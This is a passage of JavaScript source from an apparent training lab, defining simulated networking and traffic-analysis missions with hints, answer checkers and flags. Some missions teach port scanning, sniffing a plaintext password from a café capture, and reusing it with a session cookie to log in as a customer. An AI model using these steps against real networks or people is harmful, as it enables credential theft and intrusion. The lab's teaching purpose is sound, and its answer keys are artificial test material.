    const m2 = DEFENSE.find((q) => q.id === "def-ransom"), b = m2.build;
    m2.build = function(w) {
      this._w = w;
      return b.call(this, w);
    };
  }

  // src/missions/packs/netbasics.js
  var page = (title, text) => new PageSite({ "/": `<h1>${title}</h1>
<p>${text}</p>
` });
  var web = (site) => ({ name: "nginx", site });
  var NETBASICS = [{
    id: "net-address",
    track: "Networking Basics",
    level: 1,
    time: 10,
    title: "Find your place on the network",
    brief: `A network is like a street, and every machine on it is a house.

- The **IP address** is the house number, like \`10.20.5.17\`.
- The **/24** behind it says how much of the number is the street name. With /24, the first three parts are the street and the last part is the house.
- The **gateway** (also called the router) is the crossroads at the end of the street. Anything for another street goes there first.
- The **MAC address** is burned into the network card. Machines on the same street use it to hand messages to each other directly.

Find all four on your own machine.`,
    build(w) {
      const flag = this._flag = flagFor("neighbours");
      w.routed = true;
      const me = rand(20, 90), pr = rand(100, 200);
      this._ip = `10.20.5.${me}`;
      this._near = `10.20.5.${pr}`;
      this._far = `10.20.6.${pr}`;
      attacker(w, { ip: this._ip, gw: "10.20.5.1" });
      const gw = w.addHost({ name: "gateway", ips: ["10.20.5.1", "10.20.6.1"], role: "Router", forward: true });
      this._mac = gw.nics[0].mac;
      w.addHost({ name: "printer", ip: this._near, gw: "10.20.5.1", role: "Printer", services: [web(page("Printer status", "Toner 80%, paper OK."))] });
      w.addHost({ name: "scanner", ip: this._far, gw: "10.20.6.1", role: "Scanner", services: [web(page("Scanner on the next street", `You crossed the router to get here. ${flag}`))] });
      return START;
    },
    steps: [
      { do: "Show the network cards of your machine. `lo` is the machine talking to itself; `eth0` is the real card. What is your **IP address** on eth0?", hint: "ip addr   The address is after the word inet. Leave out the /24.", ask: { accept() {
        return [this._ip, `${this._ip}/24`];
      }, why: "The /24 means your street is 10.20.5, with house numbers 1 to 254.", nope: 'Look at the "inet" line under eth0, not under lo.' } },
      { do: "Now find the crossroads. What is the address of your **default gateway**?", hint: 'ip route   It is the address after "default via".', ask: { accept: "10.20.5.1", why: "Everything that is not on your own street is sent there.", nope: 'It is on the line that starts with "default via".' } },
      { do: 'Check that the gateway answers. **ping** sends a small "are you there?" and waits for the reply.', hint: "ping -c 3 10.20.5.1", check: (p) => p.out(/64 bytes from 10\.20\.5\.1:/, /ping/) },
      { do: `To talk to the gateway, your machine first had to ask the street "who has 10.20.5.1?" That question is called **ARP**, and your machine remembers the answer. What is the gateway's **MAC address**?`, hint: "ip neigh   It is the value after lladdr, six pairs separated by colons.", ask: { accept() {
        return this._mac;
      }, why: "IP addresses get a message across the world. MAC addresses get it across the street.", nope: "Run ip neigh and copy the value after lladdr on the 10.20.5.1 line. If the list is empty, ping the gateway first." } },
      { do() {
        return `There is a printer at \`${this._near}\` and a scanner at \`${this._far}\`. One of them is not on your street, so messages to it go **through the gateway**. Which address is it?`;
      }, hint: 'Compare the first three numbers with your own address. To check: ip route get ADDRESS   If it says "via", it goes through the gateway.', ask: { accept() {
        return this._far;
      }, why: "Its first three numbers differ from yours, so it is on another street.", nope: "Your street is 10.20.5. Which of the two is not on it?" } },
      submitStep("Open the page of the scanner on the other street, and submit the flag it shows.", "curl http://ADDRESS/   with the scanner address from the last step")
    ]
  }, {
    id: "net-ports",
    track: "Networking Basics",
    level: 1,
    time: 12,
    title: "Knock on the right door",
    brief: `An IP address gets you to a machine. A **port** gets you to one program on it. If the address is a building, ports are its doors, numbered 1 to 65535.

Some numbers are a habit everyone shares: **22** for SSH, **53** for DNS, **80** for web pages, **443** for encrypted web pages.

When you knock, one of three things happens:

- **open**: a program answers
- **closed**: the machine says "nobody here"
- **filtered**: silence, because a firewall threw your knock away

The machine to explore is \`srv.tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("open-door");
      const odd = this._odd = String(rand(2e4, 49e3)), f2 = pick([443, 8080, 3306]);
      this._filtered = String(f2);
      attacker(w, { services: [{ name: "print", product: "cupsd", version: "2.4.2", port: 631, bind: "127.0.0.1" }, { name: "sync", product: "syncd", version: "1.8", port: 8384 }] });
      const h2 = w.addHost({ name: "srv", ip: "10.10.10.50", dns: ["srv.tayri.lab"], role: "Server", services: [{ name: "ssh" }, web(page("Welcome", "This is door number 80.")), { name: "hidden-app", product: "app", version: "2", port: f2 }, { name: "greeter", product: "greeter", version: "1.0", port: +odd, banner: `Hello! Few people look behind door ${odd}.
${flag}
` }] });
      h2.fw.on = true;
      h2.fw.rules = [{ act: "deny", port: String(f2), from: "any" }];
      return START;
    },
    steps: [
      { do: "Start with your own doors. Your machine has two programs listening. One listens on `127.0.0.1`, which means **only this machine itself** can reach it. Which port is that?", hint: 'ss -tulpn   Look at the "Local Address:Port" column.', ask: { accept: "631", why: 'The other one listens on 0.0.0.0, which means "from anywhere".', nope: "Find the line that starts with 127.0.0.1 and read the number after the colon." } },
      { do: "Knock on door 80 of the server, and then on door 81, where nobody lives. Compare the answers.", hint: "nc -zv srv.tayri.lab 80   and then   nc -zv srv.tayri.lab 81", check: (p) => p.out(/80 \(http\) open/, /nc /) && p.out(/81 : Connection refused/, /nc /) },
      { do: "**nmap** knocks on many doors at once. Scan the server. Which port is **filtered**, so that a firewall is hiding it?", hint: "nmap srv.tayri.lab   Read the STATE column.", ask: { accept() {
        return [this._filtered, `${this._filtered}/tcp`];
      }, why: 'Closed ports answer "no". This one says nothing at all, which tells you a firewall is there.', nope: 'Look for the word "filtered" in the STATE column.' } },
      { do: "By default nmap tries only the common ports. Scan **all** of them. Which unusual high port is open?", hint: "nmap -p- srv.tayri.lab", ask: { accept() {
        return [this._odd, `${this._odd}/tcp`];
      }, why: "Moving a program to a strange port does not hide it. It takes one scan to find.", nope: "Use -p- to scan every port, and look for an open one above 20000." } },
      submitStep("Connect to that port and see who answers. Many programs introduce themselves; this is called a **banner**. Submit the flag in it.", "nc srv.tayri.lab PORT")
    ]
  }, {
    id: "net-subnet",
    track: "Networking Basics",
    level: 2,
    time: 18,
    title: "Cut a network into subnets",
    brief: `An IP address has 32 bits. The number after the slash, the **prefix**, says how many of them name the network. The rest are left for machines.

A /24 leaves 8 bits, which is 256 addresses. Two of those are special: the first is the **network address**, the name of the network itself, and the last is the **broadcast address**, which reaches everybody. That leaves 254 for machines.

Every step up in the prefix **halves** the network: a /25 has 128 addresses, a /26 has 64, a /27 has 32. Cutting one network into smaller ones is **subnetting**. It keeps groups of machines apart.

The office owns \`192.168.40.0/24\` and wants to split it into four equal parts. Use \`ipcalc\` to check your thinking, but try to work out each answer first.`,
    build(w) {
      const flag = this._flag = flagFor("subnets");
      w.routed = true;
      const n = rand(66, 188), k = cidr(`192.168.40.${n}/26`);
      this._host = `192.168.40.${n}`;
      this._net = k.net;
      this._bcast = k.bcast;
      const [need, pre] = pick([[25, 27], [28, 27], [50, 26], [100, 25], [12, 28]]);
      this._need = need;
      this._pre = pre;
      attacker(w, { ip: "192.168.40.70", plen: 29 });
      w.addHost({ name: "wiki", ip: "192.168.40.100", plen: 26, dns: ["wiki.tayri.lab"], role: "Office wiki", services: [web(page("Office wiki", `Same subnet, no router needed. ${flag}`))] });
      return START;
    },
    steps: [
      { do: "Four equal parts means going from /24 to **/26**: two steps, each cutting in half. How many **machines** fit in one /26?", hint: "A /26 has 64 addresses, and two are reserved. Check it: ipcalc 192.168.40.0/26   See Hosts/Net.", ask: { accept: "62", why: "64 addresses, minus the network address and the broadcast address.", nope: "Take the number of addresses in a /26 and subtract the two special ones." } },
      { do() {
        return `The four parts start at .0, .64, .128 and .192. A laptop has the address \`${this._host}/26\`. What is the **network address** of the part it is in?`;
      }, hint: "Find the largest starting number that is not above the last part of the address. Check it with ipcalc ADDRESS/26 and read the Network line.", ask: { accept() {
        return [this._net, `${this._net}/26`];
      }, why: "All addresses from there up to the next starting number share one subnet.", nope: "It is one of 192.168.40.0, .64, .128 or .192." } },
      { do: "What is the **broadcast address** of that same part?", hint: "It is the last address of the part, one below the start of the next one.", ask: { accept() {
        return this._bcast;
      }, why: "A message to that address reaches every machine in the subnet.", nope: "Take the starting number of the next part and subtract one." } },
      { do() {
        return `Now design one yourself. A room needs addresses for **${this._need} machines**, and you should waste as few as possible. What is the best **prefix**?`;
      }, hint: "Usable machines: /28 gives 14, /27 gives 30, /26 gives 62, /25 gives 126. Take the smallest one that is big enough.", ask: { accept() {
        return [`/${this._pre}`, String(this._pre)];
      }, why: "It is the smallest subnet that still fits them all.", nope: "Find the smallest network whose usable count is not below the number of machines." } },
      { do: "Now a real fault. The wiki at `192.168.40.100` is in your part of the office, but you cannot reach it. Try it, then look at your own address and its prefix.", hint: "ping -c 2 192.168.40.100   then   ip addr   Your prefix is /29. Run ipcalc 192.168.40.70/29 and see which addresses your machine thinks are nearby.", check: (p) => p.out(/unreachable|No route/i, /ping|curl/) && p.ran(/\bip a/) },
      { do: "With /29 your machine believes its street ends at .71, so .100 looks like somewhere else, and it knows no way there. Replace the address with the right prefix, **/26**.", hint: "sudo ip addr del 192.168.40.70/29 dev eth0   then   sudo ip addr add 192.168.40.70/26 dev eth0", check: (p) => {
        const a = p.host("tayri").nics[0].addrs;
        return a.length === 1 && a[0].ip === "192.168.40.70" && a[0].plen === 26;
      } },
      submitStep("Open the wiki and submit the flag.", "curl http://192.168.40.100/")
    ]
  }, {
    id: "net-dns",
    track: "Networking Basics",
    level: 2,
    time: 15,
    title: "Follow a name to its address",
    brief: `People remember names, machines need numbers. **DNS** translates between them. It holds different kinds of records:

- **A**: this name has this address
- **CNAME**: this name is a nickname for another name
- **MX**: mail for this domain goes to these servers, lowest number first
- **PTR**: the reverse, from address back to name

\`dig\` asks DNS directly.

Programs do something slightly different: they look in the file \`/etc/hosts\` on your own machine **first**, and ask DNS only if the name is not there. That small difference explains a lot of mysterious faults, and you are about to meet one. The domain is \`tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("resolved");
      const edge = this._edge = `edge${rand(2, 9)}.tayri.lab`;
      const [a, b] = Math.random() < 0.5 ? ["mail-north", "mail-south"] : ["mail-south", "mail-north"];
      this._mx = `${a}.tayri.lab`;
      const x = rand(70, 99);
      this._rev = `10.10.10.${x}`;
      this._revName = pick(["timeclock", "camera-hall", "doorlock", "coffee"]) + ".tayri.lab";
      attacker(w, { files: { "/etc/hosts": `127.0.0.1 localhost
10.10.14.5 tayri
# test entry from last year
10.10.10.36 intranet.tayri.lab
` } });
      w.addHost({ name: "ns1", ip: "10.10.10.2", dns: ["ns1.tayri.lab"], role: "DNS server", services: [{ name: "dns", product: "BIND", version: "9.18", port: 53 }] });
      w.addHost({ name: "www", ip: "10.10.10.20", dns: [edge], role: "Web server", services: [web(page("Tayri", "Public site."))] });
      w.addHost({ name: "intranet-old", ip: "10.10.10.36", role: "Retired server", services: [web(page("This server was retired", "If you see this page, something is sending you to the old address."))] });
      w.addHost({ name: "intranet", ip: "10.10.10.35", dns: ["intranet.tayri.lab"], role: "Intranet", services: [web(page("Intranet", `Welcome back. ${flag}`))] });
      w.zone = { "tayri.lab": [["NS", "ns1.tayri.lab"], ["MX", `20 ${b}.tayri.lab`], ["MX", `10 ${a}.tayri.lab`], ["TXT", "v=spf1 mx -all"]], "www.tayri.lab": [["CNAME", edge]], [edge]: [["A", "10.10.10.20"]], "intranet.tayri.lab": [["A", "10.10.10.35"]], [this._revName]: [["A", this._rev]] };
      return START;
    },
    steps: [
      { do: "Look up `www.tayri.lab`. It turns out to be a nickname. What is the **real name** behind it?", hint: "dig www.tayri.lab   Read the name on the CNAME line.", ask: { accept() {
        return [this._edge, this._edge + "."];
      }, why: "With a nickname, the owner can move the site to another machine without telling anybody.", nope: "It is the name to the right of CNAME." } },
      { do: "Two servers take mail for `tayri.lab`. Which one is **tried first**?", hint: "dig tayri.lab MX   The lowest number goes first.", ask: { accept() {
        return this._mx;
      }, why: "The other one is the spare, for when the first does not answer.", nope: "Compare the numbers before the names. The lowest wins." } },
      { do() {
        return `Now backwards. In a log you find the address \`${this._rev}\`. What is its **name**?`;
      }, hint: "dig -x ADDRESS", ask: { accept() {
        return [this._revName, this._revName + "."];
      }, why: "Reverse lookups turn a column of numbers in a log into something you can recognise.", nope: "Use dig -x with the address and read the PTR line." } },
      { do: "Now the fault. Open `http://intranet.tayri.lab/`. You land on a retired server.", hint: "curl http://intranet.tayri.lab/", check: (p) => p.out(/retired/, /intranet/) },
      { do: "Ask twice: `dig` asks DNS, and `getent hosts` looks it up the way programs do. The answers differ. What is the **correct** address, the one from DNS?", hint: "dig +short intranet.tayri.lab   and   getent hosts intranet.tayri.lab", ask: { accept: "10.10.10.35", why: "DNS is right. The wrong answer comes from your own machine.", nope: "Take the answer dig gives." } },
      { do: "Your `/etc/hosts` file has an old entry, and it beats DNS. Remove that line.", hint: `cat /etc/hosts   then   sudo sed -i '/intranet/d' /etc/hosts`, check: (p) => !/^[^#\n]*intranet/m.test(p.file("tayri", "/etc/hosts")) },
      submitStep("Open the intranet again and submit the flag.", "curl http://intranet.tayri.lab/")
    ]
  }, {
    id: "net-route",
    track: "Networking Basics",
    level: 3,
    time: 16,
    title: "Follow a packet through the routers",
    brief: `Your message rarely goes straight to its goal. It is passed from **router** to router, and each one decides only about the next hop. It looks in its **routing table**, a list like "for 10.2.0.0/24, hand it to 10.12.0.2".

If no line fits, the router gives up and drops the packet. That is one of the most common network faults there is.

\`traceroute\` shows each hop on the way, so you can see exactly where a journey ends.

You can reach the web server \`www\` (10.2.0.10) but not the archive \`vault\` (10.3.0.10). You are allowed to log in to the first router: \`ssh netadmin@r1\`.`,
    build(w) {
      const flag = this._flag = flagFor("routed");
      w.routed = true;
      attacker(w, { ip: "10.1.0.10", gw: "10.1.0.1" });
      const admin = { users: { netadmin: { keys: ["KEY-learner"], groups: ["sudo", "adm"] } }, sudoers: ["netadmin ALL=(ALL) NOPASSWD: ALL"], services: [{ name: "ssh" }], forward: true, role: "Router" };
      w.addHost({ name: "r1", ips: ["10.1.0.1", "10.12.0.1"], rt: { "10.2.0.0/24": "10.12.0.2" }, ...admin });
      w.addHost({ name: "r2", ips: ["10.12.0.2", "10.2.0.1", "10.3.0.1"], rt: { "10.1.0.0/24": "10.12.0.1" }, forward: true, role: "Router" });
      w.addHost({ name: "www", ip: "10.2.0.10", gw: "10.2.0.1", role: "Web server", services: [web(page("Tayri", "Public site."))] });
      w.addHost({ name: "vault", ip: "10.3.0.10", gw: "10.3.0.1", role: "Archive data", services: [web(page("Archive", `You repaired the road. ${flag}`))] });
      return START;
    },
    steps: [
      { do: "Trace the way to the web server that works. The last hop is the server itself. How many **routers** are in between?", hint: "traceroute www   Count the lines, and leave out the last one.", ask: { accept: ["2", "two"], why: "First r1, then r2, then the server.", nope: "Count the numbered lines before the server itself." } },
      { do: "Now trace the way to `vault`. At which router does the journey **end**?", hint: 'traceroute vault   A !N means "I know no route to that network". Answer with the name of the router on that line.', ask: { accept: ["r1", "10.1.0.1"], why: "r1 answers !N: it has no line for that network.", nope: "Look at the name on the line with !N." } },
      { do: "Log in to that router and read its routing table. There is a line for 10.2.0.0/24, but none for 10.3.0.0/24.", hint: "ssh netadmin@r1   then   ip route", check: (p) => p.onHost("r1", /\bip r/) },
      { do: "Both networks hang on the second router. Add the missing route, with the same next hop as the line for 10.2.0.0/24.", hint: "sudo ip route add 10.3.0.0/24 via 10.12.0.2", check: (p) => p.w.walk(p.host("r1"), "10.3.0.10", null).ok },
      { do: "Go back to your own machine and trace the way to `vault` again.", hint: "exit   then   traceroute vault", check: (p) => p.out(/vault \(10\.3\.0\.10\)\s+\d/, /traceroute|tracepath/) },
      submitStep("Open the archive page and submit the flag.", "curl http://10.3.0.10/")
    ]
  }, {
    id: "net-trouble",
    track: "Networking Basics",
    level: 3,
    time: 18,
    title: "Bring a dead connection back to life",
    brief: `"The internet does not work" can mean ten different things. The trick is to test from the bottom up and never skip a layer:

- Is the network card switched **on**?
- Can I reach my **gateway**?
- Can I reach an **address** far away?
- Can I turn a **name** into an address?

The first test that fails tells you where the fault is. This machine has **three** faults, one above the other, so fixing one reveals the next.

The right settings are written in \`network-card.txt\` in your home folder. The goal is to open \`http://news.tayri.lab/\`.`,
    build(w) {
      const flag = this._flag = flagFor("online");
      w.routed = true;
      w.strictDns = true;
      const ns = this._ns = `10.50.0.${rand(50, 59)}`;
      attacker(w, { ip: "10.50.0.20", nicDown: [0], ns: "10.50.0.99", files: { "/home/learner/network-card.txt": mine(`Network settings for this desk

address   10.50.0.20/24
gateway   10.50.0.1
dns       ${ns}

To test beyond the gateway, ping 198.51.100.10
`) } });
      w.addHost({ name: "gateway", ips: ["10.50.0.1", "198.51.100.1"], role: "Router", forward: true });
      w.addHost({ name: "ns1", ip: ns, gw: "10.50.0.1", role: "DNS server", services: [{ name: "dns", product: "BIND", version: "9.18", port: 53 }] });
      w.addHost({ name: "news", ip: "198.51.100.10", gw: "198.51.100.1", dns: ["news.tayri.lab"], role: "Web server", services: [web(page("Tayri News", `You are back online. ${flag}`))] });
      return START;
    },
    steps: [
      { do: "Read the settings card, then start at the bottom. What **state** is the network card eth0 in?", hint: 'cat network-card.txt   then   ip link   Read the word after "state" on the eth0 line.', ask: { accept: ["down", "state down"], why: "A card that is down is like a cable that is pulled out. Nothing above it can work.", nope: 'Look at the eth0 line in ip link and find the word after "state".' } },
      { do: "Switch the card on, and check that the gateway answers.", hint: "sudo ip link set eth0 up   then   ping -c 2 10.50.0.1", check: (p) => p.out(/64 bytes from 10\.50\.0\.1:/, /ping/) },
      { do: "Next layer: an address far away. Ping `198.51.100.10`, which fails, and then read your routing table.", hint: 'ping -c 2 198.51.100.10   then   ip route   There is no line that starts with "default".', check: (p) => p.out(/Network is unreachable/, /ping.*198\.51\.100\.10|curl/) && p.ran(/\bip r/) },
      { do: "Your machine knows its own street but not the way out. Add the **default route** through the gateway.", hint: "sudo ip route add default via 10.50.0.1   then   ping -c 2 198.51.100.10", check: (p) => p.out(/64 bytes from 198\.51\.100\.10/, /ping/) },
      { do: "Addresses work now, but names do not: try `ping -c 1 news.tayri.lab`. Your machine asks the wrong DNS server. Correct `/etc/resolv.conf`.", hint: 'cat /etc/resolv.conf   then   echo "nameserver ADDRESS" | sudo tee /etc/resolv.conf   with the DNS address from the card', check: (p) => p.w.resolve("news.tayri.lab", p.host("tayri")) === "198.51.100.10" && p.w.nameservers(p.host("tayri")).includes(p._mission._ns) },
      submitStep("All layers work. Open the news page and submit the flag.", "curl http://news.tayri.lab/")
    ]
  }];

  // src/missions/packs/traffic.js
  var get = (path, host, ua = "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0") => [true, `GET ${path} HTTP/1.1`, `GET ${path} HTTP/1.1\r
Host: ${host}\r
User-Agent: ${ua}\r
Accept: */*\r
\r
`];
  var ok = (body, type = "text/html") => [false, "HTTP/1.1 200 OK", `HTTP/1.1 200 OK\r
Server: nginx\r
Content-Type: ${type}\r
Content-Length: ${body.length}\r
\r
${body}`];
  var save = (w, path, cap) => w.hosts.tayri.fs.put(path, packPcap(w, cap.done()), { owner: "learner", group: "learner" });
  var T0 = () => Math.floor(Date.now() / 1e3) * 1e3 - 72e5;
  var sport = /* @__PURE__ */ (() => {
    let n = 0;
    return () => 33e3 + (n = (n + 37) % 27e3);
  })();
  var TRAFFIC = [{
    id: "pkt-handshake",
    track: "Traffic Analysis",
    level: 1,
    time: 14,
    title: "Watch two machines shake hands",
    brief: `Everything on a network travels in small **packets**. A tool like \`tcpdump\` shows them as they pass.

Before two machines exchange data over TCP, they greet each other in three packets, the **three-way handshake**:

- **SYN**, shown as \`[S]\`: "Can we talk?"
- **SYN-ACK**, shown as \`[S.]\`: "Yes. Can you hear me?"
- **ACK**, shown as \`[.]\`: "I can."

Once you can read these, you can see why a connection fails without guessing.

You need **two terminals**: one to watch, one to act. Open the second with **Super+Enter**. The server is \`10.10.10.20\`.`,
    build(w) {
      const flag = this._flag = flagFor("handshake");
      attacker(w);
      this._mystery = pick(["closed", "filtered"]);
      const h2 = w.addHost({ name: "web01", ip: "10.10.10.20", dns: ["web01.tayri.lab"], role: "Web server", services: [{ name: "nginx", site: new PageSite({ "/": { body: "<h1>Hello</h1>\n<p>The interesting part is not on this page. It is in the packets.</p>\n", headers: { "X-Lab-Flag": flag } } }) }, { name: "admin", product: "admin", version: "1", port: 8080 }, { name: "app", product: "app", version: "1", port: 9e3, active: this._mystery === "filtered" }] });
      h2.fw.on = true;
      h2.fw.rules = [{ act: "deny", port: "8080", from: "any" }, ...this._mystery === "filtered" ? [{ act: "deny", port: "9000", from: "any" }] : []];
      return START;
    },
    steps: [
      { do: "In one terminal, start watching traffic to and from the server. In the other, connect to port 80. Find the three packets of the handshake.", hint: "Terminal 1: sudo tcpdump -n -c 3 host 10.10.10.20   Terminal 2: nc -zv 10.10.10.20 80   The -c 3 stops after three packets.", check: (p) => p.out(/Flags \[S\][\s\S]*Flags \[S\.\][\s\S]*Flags \[\.\]/, /tcpdump/) },
      { do: "Now knock on port **81**, where nothing is listening, and watch again. The server does answer, but with a different flag. What is between the square brackets in **its** packet?", hint: "Terminal 1: sudo tcpdump -n -c 2 port 81   Terminal 2: nc -zv 10.10.10.20 81   Look at the second packet.", ask: { accept: ["R.", "[R.]", "R", "RST", "RST-ACK"], why: 'R is for reset: "Go away, nobody is here." The port is closed, but the machine is alive.', nope: "Look at the packet that comes from 10.10.10.20.81, after the word Flags." } },
      { do: "Port **8080** is behind a firewall. Watch what happens there. How many packets does the **server** send back?", hint: "Terminal 1: sudo tcpdump -n -c 3 port 8080   Terminal 2: nc -zv 10.10.10.20 8080   Check who sent each packet: the sender is before the > sign.", ask: { accept: ["0", "none", "zero"], why: 'Your machine asks again and again, and gets only silence. That is what "filtered" looks like on the wire.', nope: "Look at the address before the > sign on every line. Does the server ever send one?" } },
      { do: "Use what you learned. Test port **9000** the same way. Is it `closed` or `filtered`?", hint: "Terminal 1: sudo tcpdump -n -c 2 port 9000   Terminal 2: nc -zv 10.10.10.20 9000   An [R.] back means closed. Only your own [S] packets means filtered.", ask: { accept() {
        return this._mystery;
      }, why: "You read that straight from the packets.", nope: "Did the server send a reset, or nothing at all?" } },
      submitStep("tcpdump can also print what is **inside** packets. Watch port 80 with `-A` while you fetch the page with curl. The server hides a flag in a header that the page does not show.", "Terminal 1: sudo tcpdump -n -A -c 5 port 80   Terminal 2: curl http://10.10.10.20/   Look for X-Lab-Flag, then submit it.")
    ]
  }, {
    id: "pkt-cleartext",
    track: "Traffic Analysis",
    level: 2,
    time: 16,
    title: "Read a password off the wire",
    brief: `Plain **HTTP** sends everything as readable text. Anyone on the same Wi-Fi, or on any network in between, can read it. **HTTPS** wraps the same conversation in encryption (TLS).

Traffic can be saved to a file, a **capture**, and studied later. You have one from a caf\xE9, taken during a security check that the caf\xE9 agreed to: \`cafe.pcap\` in your home folder.

\`tcpdump -r FILE\` reads a capture instead of the live network. After it you can put a **filter**, such as \`port 80\` or \`host 10.0.0.5\`, to keep only the packets you want.`,
    build(w) {
      const flag = this._flag = flagFor("cleartext");
      const pass = this._pass = strong();
      attacker(w);
      shopHost(w, { site: { users: [{ name: "nora", pass, role: "customer" }, { name: "admin", pass: strong(), role: "admin" }], invoices: [[1041, "nora", "89.00", "**** 4410", flag], [1042, "sam", "159.50", "**** 9034", "not yours"]], secret: "-" }, conf: { unsafe_sql: "no", check_invoice_owner: "yes", safe_downloads: "yes", escape_html: "yes", ping_tool: "off" } });
      const me = this._victim = `192.168.50.${rand(20, 90)}`, shop = "10.10.10.20", bank = "198.51.100.200", ns = "192.168.50.1";
      const cap = new Capture(T0());
      let t2 = 0;
      const others = [101, 114, 127, 139].map((n) => `192.168.50.${n}`);
      for (let i = 0; i < 9; i++) {
        const c3 = pick(others), s2 = pick([["video.example", "198.51.100.61"], ["mail.example", "198.51.100.62"], ["maps.example", "198.51.100.63"]]);
        cap.dns(t2, c3, ns, s2[0], s2[1]);
        cap.tls(t2 + 40, c3, s2[1], sport(), s2[0], [700, 1400, 300, 1400]);
        t2 += rand(900, 2600);
      }
      cap.dns(t2, me, ns, "shop.tayri.lab", shop);
      cap.tcp(t2 + 30, me, shop, sport(), 80, "HTTP", [get("/", "shop.tayri.lab"), ok("<h1>Outdoor gear, small batches</h1>")]);
      t2 += 2e3;
      cap.tcp(t2, me, shop, sport(), 80, "HTTP", [get("/login", "shop.tayri.lab"), ok("<h1>Log in</h1>")]);
      t2 += 6500;
      const form2 = `user=nora&pass=${pass}`;
      cap.tcp(t2, me, shop, sport(), 80, "HTTP", [[true, "POST /login HTTP/1.1", `POST /login HTTP/1.1\r
Host: shop.tayri.lab\r
Content-Type: application/x-www-form-urlencoded\r
Content-Length: ${form2.length}\r
\r
${form2}`], [false, "HTTP/1.1 302 Found", `HTTP/1.1 302 Found\r
Location: /\r
Set-Cookie: session=${md52(pass)}\r
\r
`]]);
      t2 += 3e3;
      cap.dns(t2, me, ns, "bank.tayri.lab", bank);
      cap.tls(t2 + 40, me, bank, sport(), "bank.tayri.lab", [540, 1400, 620, 900]);
      t2 += 1500;
      for (let i = 0; i < 4; i++) {
        cap.tls(t2, pick(others), "198.51.100.62", sport(), "mail.example", [500, 900]);
        t2 += rand(500, 1500);
      }
      save(w, "/home/learner/cafe.pcap", cap);
      return START;
    },
    steps: [
      { do: "Open the capture and look at the first packets. Each line shows the time, then sender > receiver.", hint: "tcpdump -n -r cafe.pcap | head -20", check: (p) => p.out(/IP \d+\.\d+\.\d+\.\d+/, /tcpdump .*cafe\.pcap/) },
      { do: "Most people in the caf\xE9 use encrypted connections (port 443). **One** machine also uses plain HTTP on port 80. What is its **IP address**?", hint: "tcpdump -n -r cafe.pcap port 80   The one that is not 10.10.10.20 (the shop) is the visitor. The last number, after the final dot, is the port.", ask: { accept() {
        return this._victim;
      }, why: "Everything that machine sent to the shop is readable.", nope: "It starts with 192.168.50. Leave out the port at the end." } },
      { do: "Print the text inside those packets and find the login form being sent. What **password** did the visitor type?", hint: `tcpdump -n -A -r cafe.pcap port 80 | grep pass=   It is after "pass=".`, ask: { accept() {
        return this._pass;
      }, why: "No cracking and no guessing. It was simply there to read.", nope: "Look for a line with user=...&pass=... and copy what follows pass=" } },
      { do: "Try the same with the encrypted traffic on port 443. The contents are noise now. One thing still leaks: the **name of the site**, sent before encryption starts. Which **bank** site did that visitor open?", hint: `tshark -r cafe.pcap -Y 'tls.handshake.extensions_server_name' -T fields -e ip.src -e tls.handshake.extensions_server_name`, ask: { accept: ["bank.tayri.lab", "https://bank.tayri.lab"], why: "HTTPS hides what you do on a site, but not which site you visit.", nope: 'Find the name with "bank" in it.' } },
      submitStep("Prove the impact: log in to `http://shop.tayri.lab` as **nora** with that password, open invoice 1041, and submit the flag in its note.", `curl -i -d "user=nora&pass=PASSWORD" http://shop.tayri.lab/login   copy the session value from Set-Cookie, then   curl -b "session=VALUE" "http://shop.tayri.lab/invoice?id=1041"`)
    ]
  }, {
    id: "pkt-scan",
    track: "Traffic Analysis",
    level: 3,
    time: 18,
    title: "Spot the scanner in a capture",
    brief: `This capture, \`dmz.pcap\`, comes from the edge of a company network. Between the ordinary customers, somebody was looking for a way in, and found one.

A normal visitor opens a few connections, all to the same port. A **port scan** looks different: one address sends a **SYN** to many ports, one after another, and most of them are refused.

tcpdump can filter on flags. \`tcp[tcpflags] == tcp-syn\` keeps only the packets that **start** a connection. Put filters like that in single quotes. The server is \`10.10.10.20\`.`,
    build(w) {
      const flag = this._flag = flagFor("scan");
      attacker(w);
      const srv = "10.10.10.20", bad = this._bad = `203.0.113.${rand(30, 220)}`, door = this._door = pick([8080, 8443, 9090, 8888]);
      const cap = new Capture(T0());
      let t2 = 0;
      const good = [14, 27, 63, 88, 91].map((n) => `198.51.100.${n}`);
      const buy = () => cap.tcp(t2, pick(good), srv, sport(), 80, "HTTP", [get(pick(["/", "/products?category=bags", "/reviews", "/search?q=rope"]), "shop.tayri.lab"), ok("<h1>Tayri Gear</h1>")]);
      for (let i = 0; i < 14; i++) {
        buy();
        t2 += rand(300, 1500);
      }
      const ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 389, 443, 445, 587, 993, 995, 1433, 1521, 2049, 3e3, 3306, 3389, 5e3, 5432, 5900, 6379, 8e3, 8080, 8443, 8888, 9090, 9200, 27017];
      this._n = ports.length;
      const open = [22, 80, door], sp = 51234;
      ports.forEach((q, i) => {
        const at = t2 + i * 11, C = { src: bad, dst: srv, sport: sp, dport: q, proto: "TCP" }, S = { src: srv, dst: bad, sport: q, dport: sp, proto: "TCP" };
        cap.add(at, { ...C, flags: "S", seq: 7e3 + i });
        if (open.includes(q)) {
          cap.add(at + 4, { ...S, flags: "S.", seq: 9e3 + i, ack: 7001 + i });
          cap.add(at + 8, { ...C, flags: "R", seq: 7001 + i });
        } else cap.add(at + 4, { ...S, flags: "R.", ack: 7001 + i });
      });
      t2 += 1200;
      for (let i = 0; i < 6; i++) {
        buy();
        t2 += rand(300, 1200);
      }
      cap.tcp(t2, bad, srv, sport(), door, "HTTP", [get("/", "shop.tayri.lab:" + door, "curl/8.9.1"), ok('<h1>Backup console</h1><a href="/export/users.sql">export</a>')]);
      t2 += 4e3;
      cap.tcp(t2, bad, srv, sport(), door, "HTTP", [get("/export/users.sql", "shop.tayri.lab:" + door, "curl/8.9.1"), ok(`-- customer accounts, exported without a login
INSERT INTO users VALUES (1,'nora');
INSERT INTO users VALUES (2,'sam');
-- ${flag}
`, "text/plain")]);
      t2 += 2e3;
      for (let i = 0; i < 8; i++) {
        buy();
        t2 += rand(300, 1500);
      }
      save(w, "/home/learner/dmz.pcap", cap);
      return START;
    },
    steps: [
